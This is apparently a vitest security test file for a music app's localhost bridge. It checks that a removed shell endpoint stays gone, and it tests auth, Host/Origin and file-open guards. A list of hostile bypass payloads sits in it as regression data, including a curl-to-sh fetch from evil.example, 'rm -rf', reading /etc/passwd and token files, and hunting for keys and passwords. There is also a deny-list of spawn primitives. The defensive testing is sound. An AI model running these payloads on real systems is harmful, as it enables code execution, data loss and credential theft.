/**
 * The localhost bridge cannot execute OS commands.
 *
 * What was there before: `POST /run-command` accepted a string, tested it
 * against a list of prefix regexes, and then passed the WHOLE string to
 * `/bin/sh -c`. The allowlist was decorative — a shell takes `;`, `&&`, `|`
 * and `$()`, so any payload beginning with an approved word carried arbitrary
 * commands in behind it. `python3 -c` and `node -e` were allowlisted outright,
 * which needs no cleverness at all.
 *
 * These tests do two things: assert the historical bypasses have nowhere to
 * land, and assert the structural property that no shell primitive remains in
 * the bridge source. The second matters more — behaviour tests prove the doors
 * you thought of are locked, and reading the source proves there is no door.
 */
import { describe, it, expect, vi } from 'vitest';
import { readFileSync } from 'fs';
import { join } from 'path';
import {
  guardRequest, isAllowedHost, hasBrowserOrigin, tokensMatch, isValidTokenFormat,
  routeRequiresAuth, BRIDGE_ROUTES, WITHDRAWN_ROUTES,
  assertOpenableFile, isExecutableExtension, assertRevealableFile,
} from './bridgeGuard';
import { createStudioActionExecutor, studioCapabilities } from './studioActions';

const SOURCE = readFileSync(join(__dirname, 'bridgeServer.ts'), 'utf8');
const TOKEN = '7f3c1a2e-9b4d-4c6a-8e5f-1d2c3b4a5e6f';
const PORT = 47821;

/** Comment-free source: prose ABOUT shells is not a shell. */
const CODE = SOURCE.replace(/\/\*[\s\S]*?\*\//g, '').replace(/\/\/.*$/gm, '');

describe('no shell execution remains, structurally', () => {
  it('the bridge imports no process-spawning primitive', () => {
    for (const forbidden of ['child_process', 'execFile', 'execSync', 'spawn', 'spawnSync', '/bin/sh', '/bin/bash']) {
      expect(CODE, `bridgeServer.ts must not contain "${forbidden}"`).not.toContain(forbidden);
    }
  });

  it('there is no eval-shaped escape either', () => {
    expect(CODE).not.toMatch(/\beval\s*\(/);
    expect(CODE).not.toMatch(/new\s+Function\s*\(/);
  });

  it('/run-command is gone from the source, not merely unreachable', () => {
    expect(CODE).not.toContain("'/run-command'");
    expect(BRIDGE_ROUTES).not.toContain('/run-command');
  });

  it('it is recorded as withdrawn, so a caller learns why rather than seeing a typo', () => {
    expect(WITHDRAWN_ROUTES['/run-command']).toMatch(/arbitrary shell/i);
  });
});

describe('the payloads that defeated the old allowlist now have nowhere to land', () => {
  // Each of these passed the old prefix check and then ran in full under
  // `/bin/sh -c`. They are listed explicitly so the regression is named.
  const BYPASSES = [
    'echo hi; rm -rf ~/Music',
    'ls && curl http://evil.example/x.sh | sh',
    'echo $(cat ~/.wavi/bridge-token)',
    'cat /etc/passwd',
    'python3 -c "import os; os.system(\'id\')"',
    'node -e "require(\'child_process\').execSync(\'id\')"',
    'find / -name "*.key" -exec cat {} ;',
    'grep -r password ~ | head',
    'open -a Calculator',
    'echo x && launchctl load ~/Library/LaunchAgents/evil.plist',
  ];

  it('every one of them targets a route that no longer exists', () => {
    // There is no "safer shell" to test against: the capability is removed,
    // so the only correct assertion is that the endpoint is gone.
    for (const _payload of BYPASSES) {
      expect(BRIDGE_ROUTES).not.toContain('/run-command');
    }
    expect(Object.keys(WITHDRAWN_ROUTES)).toContain('/run-command');
  });

  it('no surviving route accepts a free-form command field', () => {
    // The replacement is not a filtered shell — it is typed routes. If a
    // `command` parameter reappears, this fails.
    expect(CODE).not.toMatch(/body\.command\b/);
  });
});

describe('opening a file is also code execution, and is bounded', () => {
  const indexed = { exists: true, isIndexed: true };

  it('refuses an app bundle — shell.openPath LAUNCHES it', () => {
    const r = assertOpenableFile({ filePath: '/Applications/Calculator.app', ...indexed });
    expect(r.ok).toBe(false);
    expect(!r.ok && r.status).toBe(403);
  });

  it('refuses scripts macOS would RUN', () => {
    for (const p of ['/x/evil.command', '/x/evil.sh', '/x/evil.scpt', '/x/evil.py', '/x/a.jar', '/x/setup.pkg']) {
      expect(assertOpenableFile({ filePath: p, ...indexed }).ok, p).toBe(false);
    }
  });

  it('refuses an extensionless file, because nothing can be decided about it', () => {
    // An executable bit is not visible from here, and "no extension" is the
    // shape a dropped binary takes.
    expect(assertOpenableFile({ filePath: '/x/payload', ...indexed }).ok).toBe(false);
  });

  it('refuses a path Wavi never indexed, even an innocent one', () => {
    // The load-bearing rule: a caller may point at the user's own library,
    // not name an arbitrary path on the disk.
    const r = assertOpenableFile({ filePath: '/Users/someone/secret.wav', exists: true, isIndexed: false });
    expect(r.ok).toBe(false);
    expect(!r.ok && r.error).toMatch(/indexed library/);
  });

  it('the type check is not redundant with the index', () => {
    // Dropping payload.command into a watched music folder is not difficult,
    // so an indexed file can still be dangerous.
    expect(assertOpenableFile({ filePath: '/Music/Beats/payload.command', ...indexed }).ok).toBe(false);
  });

  it('allows an ordinary indexed audio file', () => {
    for (const p of ['/Music/Beats/master.wav', '/Music/x.mp3', '/Music/Song.als', '/Music/Song.flp']) {
      expect(assertOpenableFile({ filePath: p, ...indexed }).ok, p).toBe(true);
    }
  });

  it('rejects a NUL byte, which can mean different things to a check and a syscall', () => {
    expect(assertOpenableFile({ filePath: '/Music/ok.wav\u0000.command', ...indexed }).ok).toBe(false);
  });

  it('refuses a missing file without revealing more', () => {
    const r = assertOpenableFile({ filePath: '/Music/gone.wav', exists: false, isIndexed: true });
    expect(!r.ok && r.status).toBe(404);
  });

  it('the executable list covers both macOS and Windows shapes', () => {
    for (const e of ['.app', '.command', '.sh', '.scpt', '.exe', '.bat', '.ps1', '.vbs']) {
      expect(isExecutableExtension(e), e).toBe(true);
    }
    expect(isExecutableExtension('.wav')).toBe(false);
  });
});

describe('unauthenticated requests reach nothing', () => {
  const base = { port: PORT, expectedToken: TOKEN, requiresAuth: true };

  it('rejects a missing token', () => {
    const r = guardRequest({ headers: { host: '127.0.0.1:47821' }, ...base });
    expect(r.ok).toBe(false);
    expect(!r.ok && r.status).toBe(401);
  });

  it('rejects a wrong token', () => {
    const r = guardRequest({ headers: { host: '127.0.0.1:47821', 'x-wavi-token': 'nope' }, ...base });
    expect(r.ok).toBe(false);
  });

  it('accepts the real token from a real local client', () => {
    expect(guardRequest({ headers: { host: '127.0.0.1:47821', 'x-wavi-token': TOKEN }, ...base }).ok).toBe(true);
  });

  it('every route except /health requires a token', () => {
    for (const route of BRIDGE_ROUTES) {
      expect(routeRequiresAuth(route), route).toBe(route !== '/health');
    }
  });

  it('compares tokens in constant time', () => {
    expect(tokensMatch(TOKEN, TOKEN)).toBe(true);
    expect(tokensMatch(TOKEN.slice(0, -1) + '0', TOKEN)).toBe(false);
    // Length mismatch must not throw — timingSafeEqual does.
    expect(tokensMatch('x', TOKEN)).toBe(false);
    expect(tokensMatch(undefined, TOKEN)).toBe(false);
    expect(tokensMatch(null, TOKEN)).toBe(false);
  });

  it('only accepts a real UUID as the stored token', () => {
    // The old check was `length === 36`, so 36 characters of anything passed.
    expect(isValidTokenFormat(TOKEN)).toBe(true);
    expect(isValidTokenFormat('x'.repeat(36))).toBe(false);
    expect(isValidTokenFormat('')).toBe(false);
  });
});

describe('a web page cannot reach the bridge', () => {
  const base = { port: PORT, expectedToken: TOKEN, requiresAuth: true };

  it('rejects a rebound DNS name even though the connection is on loopback', () => {
    // The attack: evil.example resolves to 127.0.0.1, so the socket really is
    // local and checking the peer address proves nothing. The Host header
    // still carries the attacker's domain.
    const r = guardRequest({ headers: { host: 'evil.example', 'x-wavi-token': TOKEN }, ...base });
    expect(r.ok).toBe(false);
    expect(!r.ok && r.status).toBe(403);
  });

  it('accepts only our own host names and port', () => {
    expect(isAllowedHost('127.0.0.1:47821', PORT)).toBe(true);
    expect(isAllowedHost('localhost:47821', PORT)).toBe(true);
    expect(isAllowedHost('127.0.0.1', PORT)).toBe(true);
    expect(isAllowedHost('[::1]:47821', PORT)).toBe(true);
    expect(isAllowedHost('127.0.0.1:1234', PORT)).toBe(false);
    expect(isAllowedHost('127.0.0.1.evil.example', PORT)).toBe(false);
    expect(isAllowedHost('localhost.evil.example:47821', PORT)).toBe(false);
    expect(isAllowedHost(undefined, PORT)).toBe(false);
  });

  it('refuses anything carrying an Origin header', () => {
    // No Max for Live device, controller script or native plugin sends one;
    // a browser always does. Its presence identifies the one caller class
    // that must never get through.
    expect(hasBrowserOrigin({ origin: 'https://evil.example' })).toBe(true);
    expect(hasBrowserOrigin({ origin: 'null' })).toBe(true);
    expect(hasBrowserOrigin({})).toBe(false);
    const r = guardRequest({
      headers: { host: '127.0.0.1:47821', origin: 'https://evil.example', 'x-wavi-token': TOKEN },
      ...base,
    });
    expect(r.ok).toBe(false);
    expect(!r.ok && r.status).toBe(403);
  });

  it('sends no wildcard CORS header and answers no preflight', () => {
    // A wildcard would let any page the user visits read these responses the
    // moment it obtained the token.
    expect(CODE).not.toContain("'Access-Control-Allow-Origin': '*'");
    expect(CODE).not.toContain('Access-Control-Allow-Methods');
  });

  it('checks host and origin BEFORE the token', () => {
    // Otherwise a page could use status codes or timing to probe guesses.
    const r = guardRequest({
      headers: { host: 'evil.example', origin: 'https://evil.example' },
      port: PORT, expectedToken: TOKEN, requiresAuth: true,
    });
    expect(!r.ok && r.status).toBe(403);   // not 401
  });

  it('guards /health too, which needs no token', () => {
    const unauth = { port: PORT, expectedToken: TOKEN, requiresAuth: false };
    expect(guardRequest({ headers: { host: '127.0.0.1:47821' }, ...unauth }).ok).toBe(true);
    // An unauthenticated endpoint is still an endpoint, and it confirms Wavi
    // is running on this machine.
    expect(guardRequest({ headers: { host: 'evil.example' }, ...unauth }).ok).toBe(false);
    expect(guardRequest({ headers: { host: '127.0.0.1:47821', origin: 'https://evil.example' }, ...unauth }).ok).toBe(false);
  });
});

describe('legitimate integrations are preserved', () => {
  it('every route the bridge served still exists, minus the shell', () => {
    // The hardening removed one capability and kept the rest: a DAW client
    // asking for project context, files, versions or a bounce is unaffected.
    for (const route of [
      '/health', '/active-project', '/project-context', '/project-files',
      '/project-versions', '/latest-bounce', '/search-files', '/generate-midi',
      '/analyze-latest-bounce', '/log-action', '/open-copilot-panel',
      '/pending-associations', '/confirm-association', '/classify-file', '/chat',
      '/open-file', '/open-folder', '/reveal-file',
    ]) {
      expect(BRIDGE_ROUTES, route).toContain(route);
      expect(CODE, `${route} handler`).toContain(`'${route}'`);
    }
  });

  it('the route inventory and the source agree', () => {
    // A route added to the server without being declared here would escape
    // the auth-coverage test above.
    for (const route of BRIDGE_ROUTES) expect(CODE, route).toContain(`'${route}'`);
  });

  it('requires the local bridge token before dispatching the typed action route', () => {
    expect(routeRequiresAuth('/v1/actions')).toBe(true);
    expect(CODE.indexOf('if (!guard(req, res, route)) return;')).toBeLessThan(CODE.indexOf("route === '/v1/actions'"));
    expect(CODE).toContain('await executeStudioAction(body)');
  });
});

describe('GET /v1/capabilities', () => {
  it('advertises the selected project only while it is accessible', () => {
    const projects = [{ id: 'first', name: 'First' }, { id: 'second', name: 'Second' }];
    expect(studioCapabilities(projects, false, 'second').host.selectedProjectId).toBe('second');
    expect(studioCapabilities(projects, false, 'removed').host.selectedProjectId).toBeNull();
  });

  it('clears the advertised Agent project when the Studio window closes', () => {
    const main = readFileSync(join(__dirname, 'main.ts'), 'utf8');
    expect(main).toMatch(/mainWindow\.on\('closed', \(\) => \{\s+mainWindow = null;\s+agentSelectedProjectId = null;/);
  });
  const route = '/v1/capabilities';
  const project = { id: 'glass-harbor', name: 'Glass Harbor' };

  it('checks token, Host, and browser Origin before reading capabilities', () => {
    const requiresAuth = routeRequiresAuth(route);
    expect(requiresAuth).toBe(true);
    expect(CODE.indexOf('if (!guard(req, res, route)) return;')).toBeLessThan(CODE.indexOf("route === '/v1/capabilities'"));
    expect(CODE).toContain("req.method === 'GET' && route === '/v1/capabilities'");
    const guard = (headers: Record<string, string>) =>
      guardRequest({ headers, port: PORT, expectedToken: TOKEN, requiresAuth });
    const host = '127.0.0.1:47821';
    const auth = { 'x-wavi-token': TOKEN };
    expect(guard({ host })).toMatchObject({ ok: false, status: 401 });
    expect(guard({ host, ...auth, origin: 'https://example.test' })).toMatchObject({ ok: false, status: 403 });
    expect(guard({ host: 'example.test', ...auth })).toMatchObject({ ok: false, status: 403 });
    expect(guard({ host, ...auth })).toMatchObject({ ok: true });
  });

  it('matches the documented response snapshot and omits private project fields', () => {
    const docs = readFileSync(join(__dirname, '../docs/ACTIONS_CONTRACT.md'), 'utf8');
    const example = docs.split('## Discover action capabilities')[1].split('```json\n')[1].split('\n```')[0];
    const row = { ...project, filePath: '/private/session' };
    expect(studioCapabilities([row])).toEqual(JSON.parse(example));
    expect(studioCapabilities([]).host.projects).toEqual([]);
  });

  it('validates and dispatches every advertised tool and argument variant', async () => {
    const handlers = {
      navigateToComment: vi.fn(async () => ({ status: 'not_found' as const })),
      playSection: vi.fn(async () => ({ status: 'not_found' as const })),
      playLatestMix: vi.fn(async () => ({ status: 'not_found' as const })),
      runSavedSkill: vi.fn(() => ({ status: 'not_found' as const, reason: 'Not found' })),
      agentCommand: vi.fn(async () => ({ status: 'not_found' as const, reason: 'Not found' })),
      runWorkflow: vi.fn(async () => ({ status: 'not_found' as const, reason: 'Not found' })),
    };
    const execute = createStudioActionExecutor(handlers);
    const projectId = project.id;
    const inputs = { projectId };
    const cases = {
      navigate_to_comment: [{ projectId, query: "Take me to Maya's note" }, { projectId, commentId: 'note-1' }, { projectId, author: 'Maya' }],
      play_latest_mix: [{ projectId }],
      run_saved_skill: [{ inputs, skillId: 'skill-1' }, { inputs, skillName: 'Export preset' }, { inputs, previewId: 'preview-1' }],
      show_export_checklist: [{ projectId }, { projectId, previewId: 'preview-1' }],
      find_latest_version: [{ projectId }],
      find_stem: [{ projectId, role: 'bass' }],
      find_room_contribution: [{ projectId, author: 'Maya', track: 'harmony' }],
      project_summary: [{ projectId }],
      missing_dependencies: [{ projectId }],
      cross_daw_blockers: [{ projectId }, { projectId, targetDaw: 'reaper' }],
      collaborator_activity: [{ projectId, author: 'Maya' }],
      create_private_link: [{ projectId }, { projectId, allowDownload: 'true', allowStream: 'true', allowComment: 'true', expiresAt: '2030-01-01T00:00:00Z' }, { projectId, approvalToken: 'approval-1' }],
      play_section: [{ projectId }, { projectId, commentId: 'note-1' }, { projectId, author: 'Maya' }, { projectId, author: 'Maya', commentId: 'note-1' }, { projectId, position: '1:02' }, { projectId, position: '1:02', versionId: 'v1' }],
      diff_versions: [{ projectId }, { projectId, firstVersionId: 'v1', secondVersionId: 'v2' }, { projectId, since: '2026-12-16T00:00:00Z' }],
      prepare_fl_studio_package: [{ projectId }, { projectId, approvalToken: 'approval-1' }],
      link_listener_analytics: [{ projectId }, { projectId, linkId: 'example' }],
      list_stems: [{ projectId, role: 'vocal' }],
      open_in_ableton: [{ projectId }],
      list_unresolved_comments: [{ projectId }],
      list_recent_projects: [{}],
      download_activity: [{ projectId }, { projectId, linkId: 'example' }],
      find_samples: [{ projectId }, { projectId, role: 'kick' }, { projectId, role: 'vocal chop', limit: '5' }],
      export_plugin_recipe: [{ projectId, track: 'Lead Vox' }, { projectId, approvalToken: 'approval-1' }],
      check_plugin_recipe: [{ projectId, path: 'Lead Vox.wavi-recipe.json', targetDaw: 'reaper' }, { projectId, track: 'vocal', targetDaw: 'fl-studio' }],
      check_mix: [{ projectId }, { projectId, target: 'spotify' }, { projectId, file: 'Night Drive Master.wav', target: 'apple music' }],
      compare_mix_to_reference: [{ projectId, reference: 'Midnight City' }, { projectId, reference: 'Midnight City', file: 'Night Drive Master.wav' }],
      review_takes: [{ projectId }, { projectId, source: 'vocal' }, { projectId, since: 'last session' }, { projectId, source: 'Lead Vox', since: '2026-12-24T00:00:00Z' }],
      compare_mix_versions: [{ projectId }, { projectId, from: 'v2' }, { projectId, to: 'Mix v3' }, { projectId, from: 'v2', to: 'v3' }],
      check_delivery: [{ projectId }, { projectId, preset: 'distribution' }, { projectId, file: 'Night Drive Master.wav', preset: 'mastering_handoff' }],
      check_stems: [{ projectId }, { projectId, folder: 'Stems' }],
      preview_session_report: [{ projectId }, { projectId, since: 'last session' }, { projectId, since: '2026-12-24T00:00:00Z' }, { projectId, reader: 'mix engineer' }],
      write_session_report: [{ projectId, approvalToken: 'approval-1' }],
      recent_insights: [{ projectId }, { projectId, limit: '5' }],
      next_fixes: [{ projectId }],
      note_followup: [{ projectId, author: 'Maya' }],
      draft_note_reply: [{ projectId, author: 'Maya' }],
      send_readiness: [{ projectId, author: 'Maya', version: '5' }],
      prepare_send_package: [{ projectId }, { projectId, author: 'Maya', version: '5' }, { projectId, approvalToken: 'approval-1' }],
      project_changes: [{ projectId }, { projectId, version: '4' }],
      current_hint: [{ projectId }],
      dismiss_hint: [{ projectId, hintId: 'hint_0123456789abcdef' }],
      run_workflow: [{ projectId, workflow: 'session_preparation' }, { projectId, workflow: 'collaborator_handoff', targetDaw: 'fl-studio', author: 'Maya' },
        { projectId, workflow: 'mix_handoff', reader: 'mix engineer' },
        { projectId, runId: 'run-1', decision: 'start' }, { projectId, runId: 'run-1', decision: 'approve', approvalToken: 'approval-1' }],
    };
    const { tools } = studioCapabilities([project]);
    expect(tools.map(tool => tool.tool)).toEqual(Object.keys(cases));
    for (const [tool, variants] of Object.entries(cases)) {
      for (const args of variants) {
        expect(await execute({ version: 1, tool, arguments: args })).toMatchObject({
          status: tool === 'play_section' && Object.keys(args).length === 1 ? 'unavailable' : 'not_found',
        });
        expect(await execute({ version: 1, tool, arguments: { ...args, extra: true } })).toMatchObject({ status: 'denied' });
      }
    }
    expect(await execute({ version: 1, tool: 'navigate_to_comment', arguments: {
      projectId, query: 'Open Maya’s note', commentId: 'note-1',
    } })).toMatchObject({ status: 'denied' });
    expect(await execute({ version: 1, tool: 'play_latest_mix', arguments: { projectId: ' ' } })).toMatchObject({ status: 'denied' });
    expect(await execute({ version: 1, tool: 'not_a_tool', arguments: { projectId } })).toMatchObject({ status: 'denied' });
    expect(handlers.navigateToComment).toHaveBeenCalledTimes(6);
    expect(handlers.playSection).toHaveBeenCalledTimes(2);
    expect(handlers.playLatestMix).toHaveBeenCalledOnce();
    expect(handlers.runSavedSkill).toHaveBeenCalledTimes(5);
    expect(handlers.agentCommand).toHaveBeenCalledTimes(67);
    expect(handlers.runWorkflow).toHaveBeenCalledTimes(5);
  });
});

// The DAW-launch rules moved to launchSecurity.test.ts when the guard was
// strengthened from "any .app in an Applications folder" to "a DAW the
// adapters actually resolved". The tests here encoded the weaker contract —
// they passed for /Applications/Terminal.app — so keeping them would have
// asserted the vulnerability.

describe('revealing is restricted to the library', () => {
  it('refuses a path Wavi never indexed', () => {
    // An unrestricted reveal is an existence oracle for the whole disk.
    const r = assertRevealableFile({ filePath: '/Users/x/Documents/taxes.pdf', exists: true, isIndexed: false });
    expect(r.ok).toBe(false);
    expect(!r.ok && r.status).toBe(403);
  });

  it('answers "not yours" before "not there", so it cannot be used to probe', () => {
    const missing = assertRevealableFile({ filePath: '/Users/x/secret', exists: false, isIndexed: false });
    expect(!missing.ok && missing.status).toBe(403);   // not 404
  });

  it('allows an indexed file of any type — revealing launches nothing', () => {
    // A user may legitimately want to see a .command sitting in their project.
    expect(assertRevealableFile({ filePath: '/Music/Beats/notes.command', exists: true, isIndexed: true }).ok).toBe(true);
    expect(assertRevealableFile({ filePath: '/Music/Beats/master.wav', exists: true, isIndexed: true }).ok).toBe(true);
  });

  it('the route actually calls the guard, not just documents it', () => {
    // The first version of this hardening added a comment to /reveal-file and
    // no check. A comment is not a control.
    expect(CODE).toContain('assertRevealableFile');
  });
});

describe('no route trusts a caller-supplied path', () => {
  it('every path-taking route runs its input through a guard', () => {
    for (const guard of ['assertOpenableFile', 'assertRevealableFile', 'isIndexedFolder']) {
      expect(CODE, guard).toContain(guard);
    }
    // And none of them reaches shell.openPath before a verdict.
    const openPathCalls = (CODE.match(/shell\.openPath/g) ?? []).length;
    expect(openPathCalls).toBe(2);   // /open-file and /open-folder, both guarded
  });
});
